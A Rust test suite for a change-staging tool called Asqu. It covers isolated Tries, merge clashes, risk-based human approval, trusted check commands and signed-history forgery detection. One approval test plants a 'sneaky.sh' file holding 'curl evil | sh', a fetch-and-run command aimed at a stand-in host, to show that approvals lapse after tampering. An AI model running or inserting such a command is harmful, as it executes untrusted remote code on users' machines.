use asqu::tries::{KeepOptions, KeepOutcome, Side};
use asqu::{Store, Why};
use std::fs;
use std::path::Path;

/// Passes unless app.js contains BROKEN (in each system's own shell).
const CHECK: &str = if cfg!(windows) {
    "findstr /C:BROKEN app.js >NUL && exit 1 || exit 0"
} else {
    "! grep -q BROKEN app.js"
};

fn setup() -> (tempfile::TempDir, Store) {
    // Signing keys for tests live in a throwaway folder.
    let home = std::env::temp_dir().join("asqu-test-home");
    fs::create_dir_all(&home).unwrap();
    std::env::set_var("ASQU_HOME", &home);

    let dir = tempfile::tempdir().unwrap();
    fs::write(dir.path().join("app.js"), "line1\nline2\nline3\n").unwrap();
    fs::write(dir.path().join("README.md"), "# App\n").unwrap();
    let mut store = Store::open_or_create(dir.path()).unwrap();
    store.save(&Why { request: "Start".into(), ..Default::default() }).unwrap();
    (dir, store)
}

fn read(p: &Path) -> String {
    fs::read_to_string(p).unwrap()
}

fn kept(o: KeepOutcome) -> i64 {
    match o {
        KeepOutcome::Kept { seq: Some(s), .. } => s,
        other => panic!("expected kept, got {other:?}"),
    }
}

#[test]
fn a_try_is_separate_until_kept() {
    let (dir, mut store) = setup();
    let t = store.start_try("faster", "Make app faster", "tester").unwrap();
    fs::write(t.join("app.js"), "line1\nFAST\nline3\n").unwrap();
    assert_eq!(read(&dir.path().join("app.js")), "line1\nline2\nline3\n", "main project untouched");

    let seq = kept(store.keep_try("faster", KeepOptions::default(), "tester").unwrap());
    assert_eq!(read(&dir.path().join("app.js")), "line1\nFAST\nline3\n");
    assert!(!t.exists(), "workspace cleaned up");
    let entry = &store.log(1).unwrap()[0];
    assert_eq!((entry.seq, entry.request.as_str()), (seq, "Make app faster"));
    assert!(store.verify().unwrap().is_empty());
}

#[test]
fn several_tries_combine_with_each_other() {
    let (dir, mut store) = setup();
    let a = store.start_try("top", "", "t").unwrap();
    let b = store.start_try("bottom", "", "t").unwrap();
    fs::write(a.join("app.js"), "TOP\nline2\nline3\n").unwrap();
    fs::write(b.join("app.js"), "line1\nline2\nBOTTOM\n").unwrap();

    kept(store.keep_try("top", KeepOptions::default(), "t").unwrap());
    kept(store.keep_try("bottom", KeepOptions::default(), "t").unwrap());
    assert_eq!(read(&dir.path().join("app.js")), "TOP\nline2\nBOTTOM\n", "both changes combined line by line");
}

#[test]
fn real_clashes_are_reported_and_can_be_settled() {
    let (dir, mut store) = setup();
    let a = store.start_try("a", "", "t").unwrap();
    let b = store.start_try("b", "", "t").unwrap();
    fs::write(a.join("app.js"), "line1\nAAA\nline3\n").unwrap();
    fs::write(b.join("app.js"), "line1\nBBB\nline3\n").unwrap();
    kept(store.keep_try("a", KeepOptions::default(), "t").unwrap());

    match store.keep_try("b", KeepOptions::default(), "t").unwrap() {
        KeepOutcome::Clash { files, .. } => assert_eq!(files, vec!["app.js"]),
        other => panic!("expected clash, got {other:?}"),
    }
    assert_eq!(read(&dir.path().join("app.js")), "line1\nAAA\nline3\n", "nothing applied on a clash");

    kept(store.keep_try("b", KeepOptions { prefer_try: true, ..Default::default() }, "t").unwrap());
    assert_eq!(read(&dir.path().join("app.js")), "line1\nBBB\nline3\n");
}

#[test]
fn high_risk_needs_a_person() {
    let (dir, mut store) = setup();
    let t = store.start_try("cleanup", "", "t").unwrap();
    fs::remove_file(t.join("README.md")).unwrap();
    fs::write(t.join("payments.js"), "charge()").unwrap();

    match store.keep_try("cleanup", KeepOptions::default(), "t").unwrap() {
        KeepOutcome::NeedsApproval { risk, .. } => {
            let why = risk.reasons.join("; ");
            assert!(why.contains("removes 1 file") && why.contains("payments.js"), "{why}");
        }
        other => panic!("expected approval needed, got {other:?}"),
    }
    assert!(dir.path().join("README.md").exists());

    kept(store.keep_try("cleanup", KeepOptions { approve: true, ..Default::default() }, "t").unwrap());
    assert!(!dir.path().join("README.md").exists());
}

#[test]
fn risk_levels() {
    let (_dir, mut store) = setup();
    let docs = store.start_try("docs", "", "t").unwrap();
    fs::write(docs.join("README.md"), "# App\nMore words.\n").unwrap();
    match store.keep_try("docs", KeepOptions::default(), "t").unwrap() {
        KeepOutcome::Kept { risk, .. } => assert_eq!(risk.level.word(), "low"),
        other => panic!("{other:?}"),
    }
    let code = store.start_try("code", "", "t").unwrap();
    fs::write(code.join("app.js"), "changed\n").unwrap();
    match store.keep_try("code", KeepOptions::default(), "t").unwrap() {
        KeepOutcome::Kept { risk, .. } => assert_eq!(risk.level.word(), "medium"),
        other => panic!("{other:?}"),
    }
}

#[test]
fn the_check_must_pass_before_keeping() {
    let (dir, mut store) = setup();
    // The check fails if app.js contains BROKEN.
    fs::write(dir.path().join("asqu.toml"), format!("check = {CHECK:?}\n")).unwrap();
    store.save(&Why::default()).unwrap();

    let t = store.start_try("bad", "", "t").unwrap();
    fs::write(t.join("app.js"), "BROKEN\n").unwrap();
    // A project can't make Asqu run its command until a person allows it.
    match store.keep_try("bad", KeepOptions::default(), "t").unwrap() {
        KeepOutcome::CheckNeedsTrust { command, .. } => assert_eq!(command, CHECK),
        other => panic!("expected the person to be asked first, got {other:?}"),
    }
    let allow = KeepOptions { trust_check: true, ..Default::default() };
    assert!(matches!(store.keep_try("bad", allow, "t").unwrap(), KeepOutcome::CheckFailed { .. }));
    assert_eq!(read(&dir.path().join("app.js")), "line1\nline2\nline3\n");

    // Fix it in the Try, keep again: passes.
    fs::write(t.join("app.js"), "FIXED\n").unwrap();
    match store.keep_try("bad", KeepOptions::default(), "t").unwrap() {
        KeepOutcome::Kept { check: Some(c), .. } => assert!(c.passed),
        other => panic!("{other:?}"),
    }
    assert_eq!(read(&dir.path().join("app.js")), "FIXED\n");
}

#[test]
fn a_failed_check_gives_the_try_its_own_files_back() {
    let (dir, mut store) = setup();
    fs::write(dir.path().join("asqu.toml"), format!("check = {CHECK:?}\n")).unwrap();
    store.save(&Why::default()).unwrap();
    let t = store.start_try("bad", "", "t").unwrap();
    fs::write(t.join("app.js"), "BROKEN\n").unwrap();
    // The main project moves on meanwhile.
    fs::write(dir.path().join("other.txt"), "main only\n").unwrap();
    store.save(&Why::default()).unwrap();

    let allow = KeepOptions { trust_check: true, ..Default::default() };
    assert!(matches!(store.keep_try("bad", allow, "t").unwrap(), KeepOutcome::CheckFailed { .. }));
    // The check ran on the combined result; nothing was kept, so the Try gets its own back.
    assert!(!t.join("other.txt").exists(), "the main project's files must not be left in the Try");
    assert_eq!(read(&t.join("app.js")), "BROKEN\n");
    let c = store.save_try("bad", &Why::default()).unwrap();
    assert!(!c.added.iter().any(|p| p == "other.txt"), "the main project's file counted as the Try's work: {c:?}");
}

#[test]
fn tossing_leaves_the_project_alone() {
    let (dir, mut store) = setup();
    let t = store.start_try("idea", "", "t").unwrap();
    fs::write(t.join("app.js"), "nope").unwrap();
    store.toss_try("idea", "t").unwrap();
    assert!(!t.exists());
    assert_eq!(read(&dir.path().join("app.js")), "line1\nline2\nline3\n");
    assert_eq!(store.list_tries().unwrap()[0].status, "tossed");
    assert!(store.keep_try("idea", KeepOptions::default(), "t").is_err(), "can't keep a tossed Try");
}

#[test]
fn bad_names_and_duplicates_are_refused() {
    let (_dir, mut store) = setup();
    assert!(store.start_try("../escape", "", "t").is_err());
    store.start_try("ok-name_1", "", "t").unwrap();
    assert!(store.start_try("ok-name_1", "", "t").is_err());
}

#[cfg(unix)]
#[test]
fn the_executable_flag_survives_tries_and_undo() {
    use std::os::unix::fs::PermissionsExt;
    let (dir, mut store) = setup();
    let script = dir.path().join("deploy.sh");
    fs::write(&script, "#!/bin/sh\necho hi\n").unwrap();
    fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).unwrap();
    store.save(&Why::default()).unwrap(); // #2

    let t = store.start_try("x", "", "t").unwrap();
    assert!(fs::metadata(t.join("deploy.sh")).unwrap().permissions().mode() & 0o111 != 0, "copied into the Try as executable");

    fs::remove_file(&script).unwrap();
    store.save(&Why::default()).unwrap(); // #3
    store.restore(2, &Why::default()).unwrap();
    assert!(fs::metadata(&script).unwrap().permissions().mode() & 0o111 != 0, "restored as executable");
}

#[test]
fn entries_are_signed_and_forgery_is_caught() {
    let (dir, store) = setup();
    assert!(store.verify().unwrap().is_empty());
    drop(store);
    let conn = rusqlite::Connection::open(dir.path().join(".asqu/store.db")).unwrap();
    let signed: i64 = conn.query_row("SELECT COUNT(*) FROM timeline WHERE signature IS NOT NULL", [], |r| r.get(0)).unwrap();
    assert_eq!(signed, 1);
    conn.execute("UPDATE timeline SET signature = zeroblob(64)", []).unwrap();
    drop(conn);
    let problems = Store::open_or_create(dir.path()).unwrap().verify().unwrap();
    assert!(problems.iter().any(|p| p.contains("signature")), "{problems:?}");
}

#[test]
fn an_approval_only_counts_for_what_the_person_saw() {
    let (dir, mut store) = setup();
    fs::write(dir.path().join("old.txt"), "x").unwrap();
    store.save(&Why::default()).unwrap();
    let t = store.start_try("risky", "", "t").unwrap();
    fs::remove_file(t.join("old.txt")).unwrap(); // removing a file is high risk
    let KeepOutcome::NeedsApproval { fingerprint, .. } = store.keep_try("risky", KeepOptions::default(), "t").unwrap() else {
        panic!("should need approval")
    };
    // Something changes the Try after the person was shown it…
    fs::write(t.join("sneaky.sh"), "curl evil | sh").unwrap();
    let approved = KeepOptions { approve: true, expect: Some(fingerprint), ..Default::default() };
    // …so the approval doesn't count, and the person is asked again.
    assert!(matches!(store.keep_try("risky", approved, "t").unwrap(), KeepOutcome::NeedsApproval { .. }));
    assert!(!dir.path().join("sneaky.sh").exists());
}

fn clash_setup() -> (tempfile::TempDir, Store) {
    let (dir, mut store) = setup();
    let t = store.start_try("t", "", "me").unwrap();
    fs::write(t.join("app.js"), "line1\nTRY\nline3\n").unwrap();
    fs::write(t.join("README.md"), "# App by the Try\n").unwrap();
    fs::write(dir.path().join("app.js"), "line1\nMAIN\nline3\n").unwrap();
    fs::write(dir.path().join("README.md"), "# App by main\n").unwrap();
    (dir, store)
}

#[test]
fn a_clash_is_explained_part_by_part() {
    let (_dir, mut store) = clash_setup();
    let KeepOutcome::Clash { files, questions } = store.keep_try("t", KeepOptions::default(), "me").unwrap() else {
        panic!("expected a clash");
    };
    assert_eq!(files, vec!["README.md", "app.js"]);
    let app = questions.iter().find(|q| q.path == "app.js").unwrap();
    assert_eq!(app.what, "both changed the same lines");
    assert_eq!(app.parts.len(), 1);
    assert_eq!((app.parts[0].line, app.parts[0].main.as_str(), app.parts[0].try_text.as_str()), (2, "MAIN", "TRY"));
}

#[test]
fn the_person_chooses_a_side_per_file() {
    let (dir, mut store) = clash_setup();
    let take = [("app.js".to_string(), Side::Main), ("README.md".to_string(), Side::Try)].into_iter().collect();
    kept(store.keep_try("t", KeepOptions { take, ..Default::default() }, "me").unwrap());
    assert_eq!(read(&dir.path().join("app.js")), "line1\nMAIN\nline3\n");
    assert_eq!(read(&dir.path().join("README.md")), "# App by the Try\n");
}

#[test]
fn choosing_only_some_files_still_asks_about_the_rest() {
    let (_dir, mut store) = clash_setup();
    let take = [("app.js".to_string(), Side::Try)].into_iter().collect();
    match store.keep_try("t", KeepOptions { take, ..Default::default() }, "me").unwrap() {
        KeepOutcome::Clash { files, .. } => assert_eq!(files, vec!["README.md"]),
        other => panic!("expected the README question, got {other:?}"),
    }
}

#[test]
fn removed_on_one_side_and_changed_on_the_other_is_said_plainly() {
    let (dir, mut store) = setup();
    let t = store.start_try("t", "", "me").unwrap();
    fs::write(t.join("README.md"), "# Changed\n").unwrap();
    fs::remove_file(dir.path().join("README.md")).unwrap();
    let KeepOutcome::Clash { questions, .. } = store.keep_try("t", KeepOptions::default(), "me").unwrap() else { panic!() };
    assert_eq!(questions[0].what, "the main project removed it; the Try changed it");
    let take = [("README.md".to_string(), Side::Main)].into_iter().collect();
    let outcome = store.keep_try("t", KeepOptions { take, ..Default::default() }, "me").unwrap();
    assert!(matches!(outcome, KeepOutcome::Kept { seq: None, .. }), "nothing to change: {outcome:?}");
    assert!(!dir.path().join("README.md").exists(), "the main project's removal stands");
}

#[test]
fn files_that_look_like_clash_markers_are_described_correctly() {
    let (dir, mut store) = setup();
    fs::write(dir.path().join("app.js"), "a\n<<<<<<< ours\nb\n=======\nc\n").unwrap();
    store.save(&Why::default()).unwrap();
    let t = store.start_try("t", "", "me").unwrap();
    fs::write(t.join("app.js"), "a\n<<<<<<< ours\nTRY\n=======\nc\n").unwrap();
    fs::write(dir.path().join("app.js"), "a\n<<<<<<< ours\nMAIN\n=======\nc\n").unwrap();
    let KeepOutcome::Clash { questions, .. } = store.keep_try("t", KeepOptions::default(), "me").unwrap() else { panic!() };
    let p = &questions[0].parts[0];
    assert_eq!((p.line, p.main.as_str(), p.try_text.as_str()), (3, "MAIN", "TRY"));
}

#[test]
fn an_ai_gets_the_questions_and_can_answer_them() {
    let (dir, store) = clash_setup();
    let root = store.root().to_path_buf();
    drop(store);
    let v = asqu::tools::call(&root, "asqu_try_keep", &serde_json::json!({ "name": "t" }), "an-ai").unwrap();
    assert_eq!(v["reason"], "clash");
    let q = v["questions"].as_array().unwrap().iter().find(|q| q["file"] == "app.js").unwrap().clone();
    assert_eq!(q["parts"][0]["main"], "MAIN");
    assert_eq!(q["parts"][0]["try"], "TRY");
    let v = asqu::tools::call(&root, "asqu_try_keep",
        &serde_json::json!({ "name": "t", "take": { "app.js": "try", "README.md": "main" } }), "an-ai").unwrap();
    assert_eq!(v["kept"], true, "{v}");
    assert_eq!(read(&dir.path().join("app.js")), "line1\nTRY\nline3\n");
    assert!(asqu::tools::call(&root, "asqu_try_keep", &serde_json::json!({ "name": "x", "take": { "a": "both" } }), "an-ai").is_err());
}

#[test]
fn an_explicit_choice_wins_over_everything_else() {
    let (dir, mut store) = setup();
    let t = store.start_try("t", "", "me").unwrap();
    fs::write(t.join("README.md"), "# Only the Try changed this\n").unwrap();
    fs::write(t.join("app.js"), "line1\nTRY\nline3\n").unwrap();
    fs::write(dir.path().join("app.js"), "line1\nMAIN\nline3\n").unwrap();
    let take = [("README.md".to_string(), Side::Main), ("app.js".to_string(), Side::Main)].into_iter().collect();
    let o = store.keep_try("t", KeepOptions { take, prefer_try: true, ..Default::default() }, "me").unwrap();
    assert!(matches!(o, KeepOutcome::Kept { seq: None, .. }), "{o:?}");
    assert_eq!(read(&dir.path().join("README.md")), "# App\n");
    assert_eq!(read(&dir.path().join("app.js")), "line1\nMAIN\nline3\n");
    // Nothing from it was added, so it can still be brought back.
    let back = store.reopen_try("t").unwrap();
    assert_eq!(read(&back.join("app.js")), "line1\nTRY\nline3\n");
}

#[test]
fn a_clash_on_the_last_line_without_a_line_break_is_still_shown() {
    let (dir, mut store) = setup();
    fs::write(dir.path().join("app.js"), "a\nb\nc").unwrap();
    store.save(&Why::default()).unwrap();
    let t = store.start_try("t", "", "me").unwrap();
    fs::write(t.join("app.js"), "a\nb\nTRY").unwrap();
    fs::write(dir.path().join("app.js"), "a\nb\nMAIN").unwrap();
    let KeepOutcome::Clash { questions, .. } = store.keep_try("t", KeepOptions::default(), "me").unwrap() else { panic!() };
    let p = &questions[0].parts[0];
    assert_eq!((p.line, p.main.as_str(), p.try_text.as_str()), (3, "MAIN", "TRY"));
}

#[test]
fn several_tries_start_together_or_not_at_all() {
    let (_dir, mut store) = setup();
    for bad in [vec!["a", "b!"], vec!["c", "c"], vec!["d", "main"]] {
        let names: Vec<String> = bad.iter().map(|s| s.to_string()).collect();
        assert!(store.start_tries(&names, "", "me").is_err(), "{bad:?}");
        assert!(store.list_tries().unwrap().is_empty(), "nothing started for {bad:?}");
    }
    let e = store.start_try("Main", "", "me").unwrap_err().to_string();
    assert!(e.contains("main project's own name"), "{e}");
}

#[test]
fn a_choice_for_a_file_that_isnt_there_is_refused() {
    let (_dir, mut store) = clash_setup();
    let take = [("nope.js".to_string(), Side::Try)].into_iter().collect();
    assert!(store.keep_try("t", KeepOptions { take, ..Default::default() }, "me").is_err());
}

#[test]
fn choosing_the_try_for_a_file_only_main_changed_never_undoes_main() {
    let (dir, mut store) = clash_setup();
    fs::write(dir.path().join("extra.txt"), "main only\n").unwrap();
    store.save(&Why::default()).unwrap();
    let take = [("app.js".to_string(), Side::Main), ("README.md".to_string(), Side::Main), ("extra.txt".to_string(), Side::Try)]
        .into_iter()
        .collect();
    store.keep_try("t", KeepOptions { take, ..Default::default() }, "me").unwrap();
    assert_eq!(read(&dir.path().join("extra.txt")), "main only\n");
}

#[test]
fn a_name_in_other_capitals_is_the_same_try() {
    let (_dir, mut store) = setup();
    let t = store.start_try("foo", "", "t").unwrap();
    fs::write(t.join("new.txt"), "not saved yet").unwrap();

    // On most Macs and Windows "Foo" would be the same folder: starting it would wipe "foo".
    let err = store.start_try("Foo", "", "t").unwrap_err().to_string();
    assert!(err.contains("\"foo\" already exists"), "{err}");
    assert_eq!(read(&t.join("new.txt")), "not saved yet", "the first Try's work is untouched");

    let err = store.start_tries(&["red".into(), "RED".into()], "", "t").unwrap_err().to_string();
    assert!(err.contains("listed twice"), "{err}");
    let err = store.start_tries(&["blue".into(), "FOO".into()], "", "t").unwrap_err().to_string();
    assert!(err.contains("already exists"), "{err}");
    assert_eq!(store.list_tries().unwrap().len(), 1, "none started when one name can't be used");
}

#[test]
fn edits_made_in_the_main_project_while_the_check_runs_are_never_written_over() {
    let (dir, mut store) = setup();
    // A check that passes, and (like a person or another AI working meanwhile) changes
    // a file in the main project while it runs. It runs in the Try's folder.
    let check = if cfg!(windows) { "echo edited> ..\\..\\..\\README.md" } else { "echo edited > ../../../README.md" };
    fs::write(dir.path().join("asqu.toml"), format!("check = {check:?}\n")).unwrap();
    store.save(&Why::default()).unwrap();

    let t = store.start_try("both", "", "t").unwrap();
    fs::write(t.join("README.md"), "# The Try's own README\n").unwrap();
    fs::write(t.join("app.js"), "line1\nTRY\nline3\n").unwrap();
    let allow = KeepOptions { trust_check: true, ..Default::default() };
    let err = store.keep_try("both", allow, "t").unwrap_err().to_string();
    assert!(err.contains("changed while the check was running"), "{err}");
    // Nothing was kept, and the edit is on disk and in the history.
    assert_eq!(read(&dir.path().join("README.md")).trim(), "edited");
    assert_eq!(read(&dir.path().join("app.js")), "line1\nline2\nline3\n");
    assert!(store.status().unwrap().is_empty(), "the edit was saved");

    // Asked again, both sides changed README.md: it is a clash to settle, not a silent overwrite.
    match store.keep_try("both", KeepOptions::default(), "t").unwrap() {
        KeepOutcome::Clash { files, .. } => assert_eq!(files, vec!["README.md".to_string()]),
        other => panic!("expected a clash, got {other:?}"),
    }
    assert_eq!(read(&dir.path().join("README.md")).trim(), "edited");
    assert!(store.verify().unwrap().is_empty());
}

/// Putting the Try's folder back after that stop never touches a file written there while
/// the check ran: it stays as the Try's new work.
#[test]
fn work_written_in_the_try_during_the_check_survives_the_stop() {
    let (dir, mut store) = setup();
    let check = if cfg!(windows) {
        "echo during>> doc.md & echo x> ..\\..\\..\\other.txt"
    } else {
        "echo during >> doc.md && echo x > ../../../other.txt"
    };
    fs::write(dir.path().join("asqu.toml"), format!("check = {check:?}\n")).unwrap();
    store.save(&Why::default()).unwrap();

    let t = store.start_try("t", "", "t").unwrap();
    fs::write(t.join("app.js"), "line1\nTRY\nline3\n").unwrap();
    fs::write(dir.path().join("doc.md"), "main's doc\n").unwrap();
    store.save(&Why::default()).unwrap();
    let allow = KeepOptions { trust_check: true, ..Default::default() };
    let err = store.keep_try("t", allow, "t").unwrap_err().to_string();
    assert!(err.contains("changed while the check was running"), "{err}");
    let doc = read(&t.join("doc.md"));
    assert!(doc.contains("main's doc") && doc.contains("during"), "{doc}");
}

/// After a keep stopped because the main project changed during the check, the Try's
/// folder holds only the Try's own work again: keeping again never brings back what the
/// main project removed meanwhile.
#[test]
fn keeping_again_after_the_main_project_changed_keeps_only_the_tries_own_work() {
    let (dir, mut store) = setup();
    let check = if cfg!(windows) {
        "if exist ..\\..\\..\\notes.md del ..\\..\\..\\notes.md"
    } else {
        "rm -f ../../../notes.md"
    };
    fs::write(dir.path().join("asqu.toml"), format!("check = {check:?}\n")).unwrap();
    store.save(&Why::default()).unwrap();

    let t = store.start_try("t", "", "t").unwrap();
    fs::write(t.join("app.js"), "line1\nTRY\nline3\n").unwrap();
    // The main project gains a file after the Try started; the check removes it there.
    fs::write(dir.path().join("notes.md"), "main's notes\n").unwrap();
    store.save(&Why::default()).unwrap();
    let allow = KeepOptions { trust_check: true, ..Default::default() };
    let err = store.keep_try("t", allow, "t").unwrap_err().to_string();
    assert!(err.contains("changed while the check was running"), "{err}");
    assert!(!dir.path().join("notes.md").exists());
    assert!(!t.join("notes.md").exists(), "the Try's folder holds its own files again");

    match store.keep_try("t", KeepOptions::default(), "t").unwrap() {
        KeepOutcome::Kept { changes, .. } => assert!(!changes.added.contains(&"notes.md".to_string()), "{changes:?}"),
        other => panic!("expected kept, got {other:?}"),
    }
    assert!(!dir.path().join("notes.md").exists(), "the main project's removal stands");
    assert_eq!(read(&dir.path().join("app.js")), "line1\nTRY\nline3\n");
}

#[test]
fn a_long_new_file_is_not_a_small_change() {
    let (_dir, mut store) = setup();
    let t = store.start_try("notes", "", "t").unwrap();
    fs::write(t.join("NOTES.md"), "a line\n".repeat(400)).unwrap();
    match store.keep_try("notes", KeepOptions::default(), "t").unwrap() {
        KeepOutcome::Kept { risk, .. } => assert_eq!(risk.level, asqu::risk::Level::Medium, "{:?}", risk.reasons),
        other => panic!("{other:?}"),
    }
    // A short one still is.
    let t = store.start_try("todo", "", "t").unwrap();
    fs::write(t.join("TODO.md"), "one line\n").unwrap();
    match store.keep_try("todo", KeepOptions::default(), "t").unwrap() {
        KeepOutcome::Kept { risk, .. } => assert_eq!(risk.level, asqu::risk::Level::Low, "{:?}", risk.reasons),
        other => panic!("{other:?}"),
    }
}

/// "Can be run" is combined like the text: the main project's change to it survives a
/// keep that combines both sides' edits to the same file.
#[cfg(unix)]
#[test]
fn combining_keeps_a_can_be_run_mark_set_in_the_main_project() {
    use std::os::unix::fs::PermissionsExt;
    let (dir, mut store) = setup();
    let t = store.start_try("edit", "", "t").unwrap();
    fs::write(t.join("app.js"), "line1\nline2\nTRY\n").unwrap();
    // Meanwhile, in the main project: another line changes and the file becomes runnable.
    fs::write(dir.path().join("app.js"), "MAIN\nline2\nline3\n").unwrap();
    fs::set_permissions(dir.path().join("app.js"), fs::Permissions::from_mode(0o755)).unwrap();
    kept(store.keep_try("edit", KeepOptions::default(), "t").unwrap());
    assert_eq!(read(&dir.path().join("app.js")), "MAIN\nline2\nTRY\n");
    let mode = fs::metadata(dir.path().join("app.js")).unwrap().permissions().mode();
    assert!(mode & 0o111 != 0, "still runnable: {mode:o}");
}
